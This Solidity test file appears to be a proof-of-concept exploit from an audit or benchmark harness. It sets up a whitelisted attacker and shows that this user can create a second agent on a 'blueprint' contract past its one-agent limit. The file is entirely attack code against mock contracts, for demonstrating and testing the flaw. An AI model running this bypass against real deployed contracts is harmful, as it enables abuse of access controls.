// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L03_r1 is ExhibitHarness {
    function _setup() private returns (address attacker) {
        attacker = vm.addr(0xB0B);
        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
    }

    function _attack(address attacker) private {
        vm.startPrank(attacker);
        blueprint.createAgentWithNFT(
            bytes32(uint256(1)),
            "proposal-one",
            address(0),
            "https://example.com",
            1
        );
        vm.stopPrank();

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            bytes32(uint256(2)),
            "proposal-two",
            address(0),
            "https://example.com",
            2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedSecondAgent", address(blueprint), data);
        assertTrue(ok, "whitelisted user could not create second agent");
    }

    function exploit() internal override {
        address attacker = _setup();
        _attacker(attacker);
        _impact("token_decimals", 18);
        _attack(attacker);
    }
}
